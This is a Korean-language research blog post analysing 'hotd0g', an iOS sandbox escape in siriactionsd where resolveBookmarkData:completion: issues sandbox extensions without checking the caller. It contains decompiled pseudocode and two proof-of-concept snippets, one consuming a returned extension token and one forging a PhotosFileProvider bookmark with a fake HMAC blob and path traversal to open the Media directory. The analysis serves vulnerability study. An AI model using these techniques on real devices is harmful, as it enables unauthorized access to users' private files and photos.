---
layout: post
title: "Analyzing hotd0g: iOS Sandbox Escape"
date: 2026-12-23 00:00:00 +0900
categories:
  - Research
author: Songhyun Bae
tags: [research, ios, sandbox-escape, hotd0g]
short: "hotd0g Sandbox Escape"
---

안녕하세요! 최근 iOS 보안을 공부하고 있는데요. 마침 [hotd0g](https://github.com/lostfnm/hotd0g)라는 iOS Sandbox Escape 취약점이 PoC와 함께 공개되어 분석해보았습니다. 이번 글에서는 hotd0g가 어떤 원리로 Sandbox를 탈출할 수 있는지 살펴보고 가볍게 정리해보려고 합니다.

아직 iOS를 공부하고 있는 단계라 잘못된 내용이 있을 수 있습니다! 혹시 잘못된 내용이 있으면 알려주시면 감사하겠습니다.

---

## 1. Overview

hotd0g는 iOS에서 프로세스가 자신의 Sandbox 외부에 존재하는 파일에 무단으로 접근할 수 있도록 하는 Sandbox Escape 취약점으로, `siriactionsd`에서 발생합니다.

`siriactionsd`는 Siri 및 Shortcuts와 관련된 기능을 제공하는 데몬으로, 다른 프로세스에서 이러한 기능을 사용할 수 있도록 XPC 인터페이스를 제공합니다. 또한 관련 기능을 수행하기 위해 일반적인 앱에는 부여되지 않는 Entitlement와 Sandbox 권한을 가지고 있습니다.

따라서 `siriactionsd`가 XPC 요청을 처리하는 과정에서 적절한 권한 검증을 수행하지 않는다면, 저권한 프로세스가 `siriactionsd`를 통해 자신의 권한 범위를 벗어나는 작업을 수행할 수 있게 됩니다.

hotd0g에서는 Bookmark를 처리하는 `resolveBookmarkData:completion:` 메서드에서 이러한 문제가 발생합니다. 여기에 `LocalStorage` 또는 `PhotosFileProvider`와 같은 FileProvider의 동작 방식이 결합되면서 취약점의 영향 범위가 더욱 확대됩니다.

```mermaid
flowchart LR
    subgraph APP["Sandboxed App"]
        A["Standard entitlements<br/>Limited file access"]
    end

    subgraph SIRI["siriactionsd"]
        B["Entitlement<br/>com.apple.fileprovider.fetch-url<br/><br/>Sandbox Extension issuance"]
    end

    subgraph PHOTO["PhotosFileProvider"]
        C["File access exceptions<br/>/Media/ (R/W)<br/>/Containers/ (R/W)"]
    end

    A ~~~ B ~~~ C

    APP -->|"XPC<br/>resolveBookmarkData:completion:"| SIRI
    SIRI -->|"via fileproviderd"| PHOTO
    PHOTO -.->|"Scoped URL"| SIRI
    SIRI -.->|"Sandbox Extension"| APP
```

<br>

## 2. Getting Started

취약점이 존재하는 `siriactionsd` 바이너리는 IPSW에서 추출하여 분석할 수 있습니다. 이번 분석에서는 iPhone 11(iPhone12,1)의 iOS 27.3(24C69) 펌웨어를 사용했습니다.

blacktop의 [ipsw](https://github.com/blacktop/ipsw?utm_source=chatgpt.com)를 이용하면 전체 IPSW를 다운로드하지 않고 분석에 필요한 `siriactionsd` 파일만 추출할 수 있습니다.

```bash
IPSW_URL=$(ipsw download ipsw --device iPhone12,1 --version 27.3 --urls)

ipsw extract --remote --files --pattern '.*siriactionsd.*' \
    --output firmware-27.3 "$IPSW_URL"
```

`siriactionsd`의 핵심 동작을 디컴파일해보면 다음과 같습니다.

![원문 이미지 1](/assets/img/posts/hotd0g/01.webp){: width="1806" height="834" decoding="async" loading="lazy" }

`VoiceShortcuts.VCDaemon.daemon`을 가져와 `start()`를 호출하고, 이후 메인 Run Loop를 실행하는 것을 확인할 수 있습니다. 즉, `siriactionsd` 실행 파일은 데몬을 시작하는 진입점 역할을 하며, 주요 기능은 `VoiceShortcuts` 프레임워크에 구현되어 있습니다.

`VoiceShortcuts`는 Apple이 내부적으로 사용하는 Private Framework입니다. 해당 프레임워크의 실제 구현을 확인하기 위해서는 dyld Shared Cache를 분석해야 합니다.

`ipsw` 도구를 이용하면 dyld Shared Cache 역시 추출할 수 있습니다.

```bash
ipsw extract --remote --dyld --dyld-arch arm64e \
    --output firmware-27.3 "$IPSW_URL"
```

추출된 파일 중 `dyld_shared_cache_arm64e`를 IDA로 열고 VoiceShortcuts 모듈을 찾아 로드하면 됩니다.

![원문 이미지 2](/assets/img/posts/hotd0g/02.webp){: width="944" height="546" decoding="async" loading="lazy" }

앞서 확인한 `VCDaemon.daemon`의 구현을 따라가 보면, 초기화 과정에서 `VCXPCServer`가 생성되는 것을 확인할 수 있습니다.

`VCXPCServer`는 `NSXPCListener`를 통해 `com.apple.siri.VoiceShortcuts.xpc`라는 Mach Service를 열어 외부 프로세스의 XPC 연결을 수신합니다. 연결이 허용되면 `VCVoiceShortcutManagerAccessWrapper` 객체를 통해 요청을 처리합니다.

![원문 이미지 3](/assets/img/posts/hotd0g/03.webp){: width="1518" height="604" decoding="async" loading="lazy" }

![원문 이미지 4](/assets/img/posts/hotd0g/04.webp){: width="1560" height="298" decoding="async" loading="lazy" }

`VoiceShortcuts` 모듈에는 취약점이 발생하는 `resolveBookmarkData:completion:` 메서드도 구현되어 있습니다.

![원문 이미지 5](/assets/img/posts/hotd0g/05.webp){: width="1442" height="306" decoding="async" loading="lazy" }

XPC 연결이 수락되면 `resolveBookmarkData:completion:`을 포함한 XPC 인터페이스와 이를 구현하는 `VCVoiceShortcutManagerAccessWrapper` 객체가 연결에 설정됩니다.

실제로 `launchd`의 `com.apple.siriactionsd.plist`를 살펴보면, `siriactionsd`가 제공하는 Mach Service의 목록을 확인할 수 있습니다.

![원문 이미지 6](/assets/img/posts/hotd0g/06.webp){: width="1298" height="650" decoding="async" loading="lazy" }

`MachServices`에는 총 10개의 서비스가 등록되도록 설정되어 있으며, 앞서 확인한 `com.apple.siri.VoiceShortcuts.xpc`가 포함되어 있습니다.

일반 앱에서 특정 Mach Service에 연결할 수 있는지는 Sandbox 정책과 데몬의 연결 수락 로직에 따라 결정됩니다. 커널캐시에서 일반 앱에 적용되는 `container` Sandbox Profile을 추출하고 `mach-lookup` 정책을 살펴보면, `com.apple.siri.VoiceShortcuts.xpc`가 허용 목록에 포함되어 있는 것을 확인할 수 있습니다.

![원문 이미지 7](/assets/img/posts/hotd0g/07.webp){: width="1230" height="266" decoding="async" loading="lazy" }

데몬 측에서도 일반 앱의 연결을 허용하기 때문에 별도의 특수 Entitlement 없이 해당 XPC 서비스에 연결할 수 있습니다.

<br>

## 3. Vulnerability Analysis

### 3.1. Sandbox Escape

이제 실제 취약점이 발생하는 `resolveBookmarkData:completion:` 메서드를 살펴보겠습니다. 다음은 IDA의 디컴파일 결과를 바탕으로 핵심 동작을 설명하기 위해 단순화한 Objective-C 형태의 의사코드입니다. 

```objective-c
- (void)resolveBookmarkData:(NSData *)bookmarkData
                 completion:(void (^)(FPSandboxingURLWrapper *wrapper,
                                      NSData *refreshedBookmark,
                                      NSError *error))completion
{
    NSError *error = nil;
    BOOL stale = NO;
    NSURL *url = [NSURL URLByResolvingBookmarkData:bookmarkData
                                           options:0
                                     relativeToURL:nil
                               bookmarkDataIsStale:&stale
                                             error:&error];
    if (!url) {
        completion(nil, nil, error);
        return;
    }

    BOOL didStart = [url startAccessingSecurityScopedResource];
    NSFileCoordinator *coordinator = [NSFileCoordinator new];
    
    [coordinator coordinateReadingItemAtURL:url options:0 error:&error
                                 byAccessor:^(NSURL *coordinatedURL) {
        BOOL writable = [coordinatedURL wf_fileIsWritable];
        FPSandboxingURLWrapper *wrapper =
            [FPSandboxingURLWrapper wrapperWithURL:coordinatedURL
                                         readonly:!writable
                                            error:&error];

        NSData *refreshedBookmark = nil;
        if (stale) {
            refreshedBookmark = [coordinatedURL bookmarkDataWithOptions:0
                                          includingResourceValuesForKeys:nil
                                                           relativeToURL:nil
                                                                   error:&error];
        }
        if (didStart) [url stopAccessingSecurityScopedResource];
        completion(wrapper, refreshedBookmark, error);
    }];
}
```

전체적인 동작은 크게 복잡하지 않습니다. 인자로 전달받은 Bookmark 데이터를 URL로 복원하고, 해당 URL을 기반으로 `FPSandboxingURLWrapper` 객체를 생성하여 호출자에게 반환합니다.

문제는 이러한 과정에서 호출자가 해당 기능을 사용할 권한이 있는지 별도로 검증하지 않는다는 점입니다.

Bookmark 데이터는 `URLByResolvingBookmarkData:options:relativeToURL:bookmarkDataIsStale:error:`를 통해 URL로 복원합니다. 여기서 Security Scope가 포함되지 않은 일반 Bookmark도 URL로 복원될 수 있습니다.

URL 복원에 성공하는 것과 실제 파일 접근 권한을 획득하는 것은 별개입니다. 

```objective-c
NSURL *url = [NSURL URLByResolvingBookmarkData:bookmarkData
                                       options:0
                                 relativeToURL:nil
                           bookmarkDataIsStale:&stale
                                         error:&error];
```

이후 `startAccessingSecurityScopedResource`를 호출하여 URL에 연결된 Security Scope를 사용하고자 합니다. 이 메서드는 접근 권한 활성화에 성공하면 `true`, 실패하면 `false`를 반환합니다.

```objective-c
BOOL didStart = [url startAccessingSecurityScopedResource];
```

여기서 반환값이 `false`이더라도 요청 처리를 중단하지 않습니다. 따라서 일반 앱이 Security Scope가 포함되지 않은 Bookmark를 전달하더라도 이후 로직이 계속 실행됩니다.

이후 `NSFileCoordinator` 객체를 생성하고, `coordinateReadingItemAtURL:options:error:byAccessor:`를 호출합니다. `NSFileCoordinator`는 여러 프로세스에서 동일한 파일에 접근할 때 파일 접근을 조정하기 위해 사용되는 클래스입니다.

파일 접근이 조정되면 Accessor Block에 전달된 URL을 대상으로 `wf_fileIsWritable`을 호출하여 쓰기 가능 여부를 확인하고, 이를 바탕으로 `FPSandboxingURLWrapper` 객체를 생성합니다.

```objective-c
NSFileCoordinator *coordinator = [NSFileCoordinator new];

[coordinator coordinateReadingItemAtURL:url options:0 error:&error
                             byAccessor:^(NSURL *coordinatedURL) {
    BOOL writable = [coordinatedURL wf_fileIsWritable];
    FPSandboxingURLWrapper *wrapper =
        [FPSandboxingURLWrapper wrapperWithURL:coordinatedURL
                                     readonly:!writable
                                        error:&error];

    NSData *refreshedBookmark = nil;
    if (stale) {
        refreshedBookmark = [coordinatedURL bookmarkDataWithOptions:0
                                      includingResourceValuesForKeys:nil
                                                       relativeToURL:nil
                                                               error:&error];
    }
    if (didStart) [url stopAccessingSecurityScopedResource];
    completion(wrapper, refreshedBookmark, error);
}];
```

여기서 주목해야 할 부분은 `FPSandboxingURLWrapper`입니다.

iOS에서는 Sandbox에 의해 접근이 제한된 리소스에 대해서도 Sandbox Extension을 통해 추가적인 접근 권한을 부여받을 수 있습니다. Sandbox Extension은 특정 리소스에 대한 접근 권한을 동적으로 부여하기 위해 사용되는 토큰입니다.

`FPSandboxingURLWrapper`는 URL과 이에 대한 접근 권한을 함께 전달하기 위해 사용되는 객체입니다. 내부적으로 Sandbox Extension의 발급을 요청하며, 발급 가능 여부는 해당 프로세스의 Sandbox 정책과 유효 권한에 따라 결정됩니다.

즉, `siriactionsd`가 해당 경로와 토큰 종류에 대한 Sandbox Extension 발급에 성공해 래퍼를 반환하면, 일반 앱은 토큰을 소비한 뒤 해당 경로에 접근할 수 있습니다.

실제로 `siriactionsd`의 Sandbox Profile과 Entitlement를 살펴보면 일반 앱보다 넓은 범위의 파일에 접근할 수 있는 권한을 가지고 있음을 확인할 수 있습니다. 예시로 `/Library/Caches/com.apple.Pasteboard/` 경로에 대한 읽기 권한과 이에 관련된 읽기 전용 Sandbox Extension 발급 규칙을 확인할 수 있습니다.

```xml
<key>com.apple.security.exception.files.home-relative-path.read-only</key>
<array>
    <string>/Library/Caches/com.apple.Pasteboard/</string>
    <string>/Library/Shortcuts/QuarantineAsset/</string>
</array>
```

```scheme
(allow file-issue-extension
    (require-all
        (extension-class "com.apple.app-sandbox.read")
        (extension "com.apple.security.exception.files.home-relative-path.read-only")
    )
)
```

이를 확인하기 위해 일반 앱에서 `/Library/Caches/com.apple.Pasteboard/` 경로의 북마크를 siriactionsd에 전달하고, 반환된 토큰을 소비하기 전후의 접근 결과를 비교하는 간단한 PoC를 작성했습니다. 핵심 코드는 다음과 같습니다.

```objective-c
NSString *path = @"/private/var/mobile/Library/Caches/com.apple.Pasteboard";

// 1. 요청 전: 일반 앱에서는 열 수 없는지 확인
int fd = open(path.fileSystemRepresentation, O_RDONLY);
int beforeErrno = fd >= 0 ? 0 : errno;
if (fd >= 0) close(fd);

// 2. Security Scope 옵션 없이 일반 Bookmark 생성
NSError *bookmarkError = nil;
NSData *bookmark = [[NSURL fileURLWithPath:path]
    bookmarkDataWithOptions:0
    includingResourceValuesForKeys:nil
    relativeToURL:nil
    error:&bookmarkError];

// 3. Bookmark를 siriactionsd에 전달하고 래퍼의 토큰을 받음
__block NSData *token = nil;
dispatch_semaphore_t done = dispatch_semaphore_create(0);

[gProxy resolveBookmarkData:bookmark
                 completion:^(FPSandboxingURLWrapper *wrapper,
                              NSData *updatedBookmark,
                              NSError *error) {
    if (wrapper) token = [(id)wrapper valueForKey:@"scope"];
    dispatch_semaphore_signal(done);
}];

dispatch_semaphore_wait(done, dispatch_time(DISPATCH_TIME_NOW,
                                            8 * NSEC_PER_SEC));

// 4. 반환된 Sandbox Extension을 앱에서 소비
NSMutableData *terminated = [token mutableCopy];
char zero = 0;
[terminated appendBytes:&zero length:1];
int64_t handle = sandbox_extension_consume(terminated.bytes);

// 5. 같은 경로를 다시 열어 접근 변화를 확인
fd = open(path.fileSystemRepresentation, O_RDONLY);
int afterErrno = fd >= 0 ? 0 : errno;
if (fd >= 0) close(fd);

NSLog(@"before=%d, token=%lu bytes, handle=%lld, after=%d",
      beforeErrno, (unsigned long)token.length, handle, afterErrno);

```

아래는 실제 비탈옥 기기인 iPhone 15(iOS 27.2.1)에서 PoC를 실행한 모습입니다. 기존에는 Sandbox에 의해 접근이 제한되었던 경로를 Sandbox Extension을 전달받은 이후에는 열 수 있는 것을 확인할 수 있습니다.

<figure class="image-pair" aria-label="일반 Bookmark PoC 실행 결과 비교">
  <img src="{{ '/assets/img/posts/hotd0g/08.webp' | relative_url }}" alt="일반 Bookmark PoC 실행 후 파일 접근에 성공한 화면" width="1179" height="2556" decoding="async" loading="lazy">
  <img src="{{ '/assets/img/posts/hotd0g/09.webp' | relative_url }}" alt="일반 Bookmark PoC 실행 전 파일 접근이 차단된 화면" width="1179" height="2556" decoding="async" loading="lazy">
</figure>

### 3.2. Extending the Impact

앞서 살펴본 방식은 `siriactionsd`의 권한에 따라 접근할 수 있는 범위가 제한됩니다. 하지만 hotd0g에서는 FileProvider를 이용하여 이러한 범위를 더욱 확장합니다.

먼저 `siriactionsd`에는 `com.apple.fileprovider.fetch-url`라는 특이한 Entitlement가 하나 있습니다.

```xml
<key>com.apple.fileprovider.fetch-url</key>
<true/>
```

FileProvider는 파일 제공자가 관리하는 파일이나 디렉터리를 다른 앱에서도 사용할 수 있도록 중개하는 시스템입니다. 우리가 iOS의 파일 앱에서 iCloud Drive나 다양한 외부 저장소에 접근할 수 있는 것도 FileProvider와 관련이 있습니다.

일반 앱도 Document Picker 등의 공개 API를 통해 FileProvider가 관리하는 파일에 접근할 수 있습니다. `com.apple.fileprovider.fetch-url`은 FileProvider를 이용하기 위한 필수 Entitlement는 아니며, 이번 분석에서는 FileProvider 식별자의 검증 방식에 관여하는 것을 확인했습니다.

앞에서 살펴본 Bookmark는 일반적인 파일에 대한 정보뿐만 아니라 FileProvider가 관리하는 항목에 대한 정보도 포함할 수 있습니다. 이러한 Bookmark를 복원할 때는 해당 항목의 실제 URL을 얻기 위해 FileProvider가 관여하게 됩니다.

FileProvider 확장 프로그램은 독립적인 프로세스로 실행되며, 각각의 Sandbox Profile과 Entitlement를 가지고 있습니다.

예를 들어 `PhotosFileProvider`의 Entitlement를 살펴보면 다음과 같은 파일 접근 예외가 존재합니다.

```xml
<key>com.apple.security.exception.files.home-relative-path.read-write</key>
<array>
    <string>/Containers/</string>
    <string>/Media/</string>
</array>
```

위 Entitlement를 통해 `PhotosFileProvider`는 일반 앱보다 넓은 범위의 파일에 읽기 및 쓰기 접근 권한을 가지고 있습니다.

`PhotosFileProvider`가 항목의 URL을 반환하면, FileProvider 확장 측의 `FPXExtensionContext`는 그 URL로 `FPSandboxingURLWrapper`를 생성합니다. 이 과정에서 URL에 대한 Sandbox Extension 발급을 요청하고, 생성된 래퍼를 XPC 응답으로 전달합니다.

수신 측은 래퍼를 역직렬화하면서 `assembleURL:sandbox:physicalURL:physicalSandbox:`를 호출합니다. 다음은 전달받은 scope를 URL에 연결하는 부분만 추린 의사코드입니다.

```objective-c
+ (NSURL *)assembleURL:(NSURL *)url
               sandbox:(NSData *)sandbox
           physicalURL:(NSURL *)physicalURL
       physicalSandbox:(NSData *)physicalSandbox
{
    if (url && sandbox)
        __CFURLAttachSecurityScopeToFileURL(url, sandbox);

    if (physicalURL && physicalSandbox)
        __CFURLAttachSecurityScopeToFileURL(physicalURL, physicalSandbox);

    // physicalURL 연결 등 나머지 처리 생략
    return url;
}
```

이로써 FileProvider가 전달한 Security Scope가 URL에 연결됩니다. 이후 `siriactionsd`가 `startAccessingSecurityScopedResource`를 호출하면 해당 scope를 사용할 수 있습니다.

즉, `PhotosFileProvider`를 거쳐 Bookmark를 복원하면 Sandbox Extension이 연결된 Security-Scoped URL을 전달받을 수 있습니다.

이제 다시 처음에 살펴봤던 `resolveBookmarkData:completion:` 메서드로 돌아가 보겠습니다.

```objective-c
BOOL didStart = [url startAccessingSecurityScopedResource];
```

앞서 일반 Bookmark를 사용했을 때와 달리, 이번에는 FileProvider에서 전달받은 Security Scope가 존재합니다.

따라서 `siriactionsd`는 FileProvider로부터 전달받은 Sandbox Extension을 사용하여 확장된 권한으로 이후 로직을 수행하게 됩니다. 이로 인해 기존에는 실패했던 해당 경로에 대한 Sandbox Extension 발급이 가능해지고, 이를 `FPSandboxingURLWrapper` 객체에 담아 일반 앱에 반환할 수 있게 됩니다.

추가로 FileProvider 관련 Bookmark를 분석하면서 흥미로웠던 부분은 Blob에 대한 검증 과정입니다.

분석한 FileProvider 식별자의 Blob에는 HMAC-SHA256 기반 인증 정보가 포함되어 있음을 확인했습니다. HMAC은 비밀키를 사용하여 메시지의 무결성과 출처를 인증하는 방식입니다.

```txt
fp:/<blob>/<provider>/<domain>/<item>
fp:/<base64 HMAC>/com.apple.CloudDocs.iCloudDriveFileProvider/<domain UUID>/__fp/fs/fileID(58147)
```

그런데 `fileproviderd`의 식별자 처리 로직을 살펴보면 호출자의 Entitlement에 따라 검증 방식이 달라지는 것을 확인할 수 있습니다. 다음은 IDA의 디컴파일 결과에서 핵심 로직만 추려 정리한 의사코드입니다.

```objective-c
BOOL canFetchURL =
    [xpcConnection hasEntitlement:@"com.apple.fileprovider.fetch-url"];

if (!canFetchURL && !consumerIdentifier) {
    completion(nil, FPNotPermittedError());
    return;
}

FPItemID *itemID;
if (canFetchURL) {
    itemID = [accessControlStore
        parseUnverifiedBookmark:bookmarkableString];
} else {
    itemID = [accessControlStore
        verifyBookmark:bookmarkableString
            auditToken:callerAuditToken
    consumerIdentifier:consumerIdentifier];
}
```

앞서 확인했던 `com.apple.fileprovider.fetch-url`이 바로 이 과정에서 사용됩니다. 이번에 분석한 호출 경로에서는 해당 Entitlement에 따라 일반적인 HMAC 검증 대신 `parseUnverifiedBookmark:`를 사용하는 것을 확인할 수 있습니다.

결과적으로 최초 요청자의 권한과 중간에서 요청을 처리하는 프로세스의 권한 차이로 인해 취약점의 영향 범위가 더욱 확대됩니다.

이를 확인하기 위해 PhotosFileProvider를 이용하는 경우와 일반 Bookmark를 이용하는 경우의 파일 접근 결과를 비교하는 간단한 PoC를 작성했습니다. 코드의 핵심 부분은 다음과 같습니다.

```objective-c
NSString *path = @"/private/var/mobile/Media";

// 1. 일반 Bookmark: 접근 권한이 생기는지 확인
NSDictionary *direct = hd_grant_unchecked(path);
int fd = open(path.fileSystemRepresentation, O_RDONLY);
int afterRegular = fd >= 0 ? 0 : errno;
if (fd >= 0) close(fd);

// 2. PhotosFileProvider 식별자의 blob을 다른 32바이트 값으로 교체
NSData *carrier = nil;
NSString *originalBlob = nil;
FPCarrier(&carrier, &originalBlob, NULL);

uint8_t bytes[32];
memset(bytes, 0x04, sizeof(bytes));
NSString *alternateBlob = [[NSData dataWithBytes:bytes length:sizeof(bytes)]
    base64EncodedStringWithOptions:0];

NSString *fpID = FPIDMake(alternateBlob,
    @"com.apple.mobileslideshow.PhotosFileProvider",
    @"",
    @"../../../../../Media");

NSString *rebuildError = nil;
NSData *forged = RebuildWithKey(carrier, 0x2070,
    [fpID dataUsingEncoding:NSUTF8StringEncoding],
    0x0101, NO, &rebuildError);

// 3. 조작한 Bookmark를 XPC로 전달하고 반환 토큰을 소비
NSDictionary *photos = ReplyShapeResolve(forged, @"photos");

fd = open(path.fileSystemRepresentation, O_RDONLY);
int afterPhotos = fd >= 0 ? 0 : errno;
if (fd >= 0) close(fd);

NSLog(@"regular=%d (%@), photos=%d (%@, %@ B)",
      afterRegular, direct[@"stage"],
      afterPhotos, photos[@"state"], photos[@"tokenBytes"]);
```

아래는 실제 비탈옥 기기인 iPhone 15(iOS 27.2.1)에서 PoC를 실행한 모습입니다. 일반 Bookmark로는 접근할 수 없었던 디렉터리를 FileProvider를 거친 이후에는 열 수 있는 것을 확인할 수 있습니다.

<figure class="image-pair" aria-label="PhotosFileProvider PoC 실행 결과 비교">
  <img src="{{ '/assets/img/posts/hotd0g/11.webp' | relative_url }}" alt="PhotosFileProvider PoC 실행 후 파일 접근에 성공한 화면" width="1179" height="2556" decoding="async" loading="lazy">
  <img src="{{ '/assets/img/posts/hotd0g/10.webp' | relative_url }}" alt="PhotosFileProvider PoC 실행 전 파일 접근이 차단된 화면" width="1179" height="2556" decoding="async" loading="lazy">
</figure>

공개된 hotd0g의 README에서는 `LocalStorage`를 통한 영향 범위 확대 사례도 소개하고 있습니다. 이번 글에서는 해당 방식의 재현은 다루지 않습니다.

<br>

## 4. Conclusion

hotd0g의 README에서는 비슷한 기능을 제공하는 `resolveFilePath:workflowID:completion:` 메서드도 함께 소개하고 있습니다.

해당 메서드에서는 `VCAccessSpecifier`의 `allowFileBookmarksAccess`를 통해 호출자의 권한을 확인한 후, `WFDatabase`에 저장된 Bookmark를 가져와 처리합니다. 반면 앞서 살펴본 `resolveBookmarkData:completion:`에서는 이러한 권한 검사가 누락되어 있습니다.

```objective-c
- (void)resolveFilePath:(NSString *)path
             workflowID:(NSString *)workflowID
             completion:(void (^)(FPSandboxingURLWrapper *, NSError *))completion
{
    if (![self.accessSpecifier allowFileBookmarksAccess]) {
        completion(nil, [NSError vc_voiceShortcutErrorWithCode:1011 reason:@"Access was denied"]);
        return;
    }

    NSError *error = nil;
    NSData *bookmark = [[WFDatabase defaultDatabase]
                          bookmarkDataForWorkflowID:workflowID
                                               path:[path stringByStandardizingPath]
                                              error:&error];
    if (!bookmark) { completion(nil, error); return; }

    BOOL stale = NO;
    NSURL *url = [NSURL URLByResolvingBookmarkData:bookmark.bookmarkData
                                           options:0
                                     relativeToURL:nil
                               bookmarkDataIsStale:&stale
                                             error:&error];
    if (!url) { completion(nil, error); return; }

    [url startAccessingSecurityScopedResource];
    NSFileCoordinator *coordinator = [NSFileCoordinator new];
    [coordinator coordinateReadingItemAtURL:url options:0 error:&error byAccessor:^(NSURL *u) {
        BOOL writable = [u wf_fileIsWritable];
        FPSandboxingURLWrapper *wrapper =
            [FPSandboxingURLWrapper wrapperWithURL:u readonly:!writable error:&error];
        completion(wrapper, error);
    }];
}
```

따라서 `resolveBookmarkData:completion:`에서도 호출자의 권한을 검증하는 과정이 필요해 보입니다.

최근에는 이 Sandbox Escape를 다른 취약점과 체이닝하거나 이를 활용한 다양한 Tweak들도 개발되고 있는데, 시간이 된다면 이러한 사례들도 분석해 볼 생각입니다.

그리고 hotd0g라는 이름은 어떻게 지어졌는지 궁금했는데, 별다른 의미는 없었던 것 같습니다. 😬

![원문 이미지 12](/assets/img/posts/hotd0g/12.webp){: width="1945" height="334" decoding="async" loading="lazy" }

<br>

## 5. References

- [https://github.com/lostfnm/hotd0g](https://github.com/lostfnm/hotd0g)
- [NSURL | Apple Developer Documentation](https://developer.apple.com/documentation/foundation/nsurl?language=objc)
- [About Files and Directories](https://developer.apple.com/library/archive/documentation/FileManagement/Conceptual/FileSystemProgrammingGuide/Introduction/Introduction.html#//apple_ref/doc/uid/TP40010672-CH1-SW1)
- [URLByResolvingBookmarkData:options:relativeToURL:bookmarkDataIsStale:error: | Apple Developer Documentation](https://developer.apple.com/documentation/foundation/nsurl/urlbyresolvingbookmarkdata:options:relativetourl:bookmarkdataisstale:error:)
- [startAccessingSecurityScopedResource() | Apple Developer Documentation](<https://developer.apple.com/documentation/foundation/nsurl/startaccessingsecurityscopedresource()>)

---
